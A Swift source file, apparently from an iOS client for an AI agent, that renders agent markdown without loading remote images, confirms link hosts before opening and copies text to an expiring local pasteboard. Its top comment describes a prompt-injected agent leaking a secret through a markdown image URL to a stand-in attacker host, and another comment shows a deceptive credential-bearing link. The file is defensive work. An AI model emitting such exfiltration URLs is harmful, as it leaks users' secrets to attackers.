import Foundation
import LaneworkDesign
import MarkdownUI
import SwiftUI
import UniformTypeIdentifiers

// The agent's text is shaped by input nobody vetted (web pages, repos, issues). A markdown image is
// fetched the moment its bubble shows, so a prompt-injected agent could print
// `![](https://evil.example/?d=<secret>)` and the phone would send the secret out with no tap.
// The transcript therefore never loads a remote image: both providers below draw a quiet
// placeholder and touch no network.

/// Draws a block image as a placeholder naming where it would have come from. Never fetches.
struct BlockedImageProvider: ImageProvider {
    func makeImage(url: URL?) -> some View {
        BlockedImageLabel(url: url)
    }
}

/// Draws an image inside a line of text as a photo glyph. Never fetches.
struct BlockedInlineImageProvider: InlineImageProvider {
    /// How to draw file chips (`FilePathChip.linkify`); nil leaves them as the glyph.
    var chipStyle: FileChipStyle?

    func image(with url: URL, label: String) async throws -> Image {
        // The icon of a file chip: drawn on the phone from the path in the URL, no network. Never throws,
        // since one failure would drop every image of the paragraph.
        if let chip = FilePathChip.chip(from: url, scheme: FilePathChip.iconScheme), let chipStyle {
            return await FileChipImage.image(for: chip, style: chipStyle)
        }
        return BlockedImage.inlineGlyph
    }
}

/// What a blocked image shows instead of its pixels.
enum BlockedImage {
    static let symbol = "photo"

    /// The caption under the glyph: the host it points at, so the reader sees where it would go.
    static func caption(for url: URL?) -> String {
        guard let host = url?.host(percentEncoded: false), !host.isEmpty else {
            return "Image not loaded"
        }
        return "Image from \(host) not loaded"
    }

    /// A glyph, not the image. The alt text stays in the markdown source for Copy.
    static var inlineGlyph: Image { Image(systemName: symbol) }
}

struct BlockedImageLabel: View {
    let url: URL?

    var body: some View {
        Label(BlockedImage.caption(for: url), systemImage: BlockedImage.symbol)
            .font(LaneworkFont.caption)
            .foregroundStyle(Palette.secondaryText)
            .lineLimit(2)
    }
}

/// Which links in agent text may open, and how.
enum SafeLink {
    enum Decision: Equatable {
        /// A web link: ask first, naming the host, because the link text can disguise it.
        case confirm(host: String)
        /// Any other scheme (`javascript:`, `tel:`, app schemes, files) or a malformed link.
        case refuse
    }

    static func decision(for url: URL) -> Decision {
        guard let scheme = url.scheme?.lowercased(), scheme == "https" || scheme == "http" else {
            return .refuse
        }
        // Credentials in a link (`https://bank.example@evil.example`) only serve to mislead.
        guard url.user(percentEncoded: true) == nil, url.password(percentEncoded: true) == nil else {
            return .refuse
        }
        guard let host = url.host(percentEncoded: false), !host.isEmpty,
            !host.unicodeScalars.contains(where: { CharacterSet.whitespacesAndNewlines.contains($0) })
        else { return .refuse }
        return .confirm(host: host)
    }
}

extension View {
    /// Renders markdown without loading any remote image.
    func safeMarkdownImages(chipStyle: FileChipStyle? = nil) -> some View {
        self
            .markdownImageProvider(BlockedImageProvider())
            .markdownInlineImageProvider(BlockedInlineImageProvider(chipStyle: chipStyle))
    }
}

/// Routes every link tapped inside the content through `SafeLink`: web links open after the reader
/// confirms the host, anything else is dropped.
struct SafeLinkModifier: ViewModifier {
    /// The system's action, read from outside the override below.
    @Environment(\.openURL) private var systemOpenURL
    @State private var pending: PendingLink?

    struct PendingLink: Identifiable {
        let url: URL
        let host: String
        var id: URL { url }
    }

    func body(content: Content) -> some View {
        content
            .environment(
                \.openURL,
                OpenURLAction { url in
                    switch SafeLink.decision(for: url) {
                    case .confirm(let host):
                        pending = PendingLink(url: url, host: host)
                        return .handled
                    case .refuse:
                        return .discarded
                    }
                }
            )
            .confirmationDialog(
                pending.map { "Open \($0.host)?" } ?? "",
                isPresented: Binding(
                    get: { pending != nil }, set: { if !$0 { pending = nil } }),
                titleVisibility: .visible,
                presenting: pending
            ) { link in
                Button("Open") { systemOpenURL(link.url) }
                Button("Cancel", role: .cancel) {}
            } message: { link in
                Text(link.url.absoluteString)
            }
    }
}

extension View {
    /// Only `http` and `https` links open, and only after the reader confirms the host.
    func safeLinks() -> some View {
        modifier(SafeLinkModifier())
    }
}

/// Copies text for this phone only: not to Universal Clipboard, and gone after a short while, since
/// agent text can hold code, paths or secrets.
enum SafePasteboard {
    static let lifetime: TimeInterval = 120

    static func items(_ text: String) -> [[String: Any]] {
        [[UTType.plainText.identifier: text]]
    }

    static func options(now: Date = .now) -> [UIPasteboard.OptionsKey: Any] {
        [.localOnly: true, .expirationDate: now.addingTimeInterval(lifetime)]
    }

    @MainActor static func copy(_ text: String, to pasteboard: UIPasteboard = .general) {
        pasteboard.setItems(items(text), options: options())
    }
}
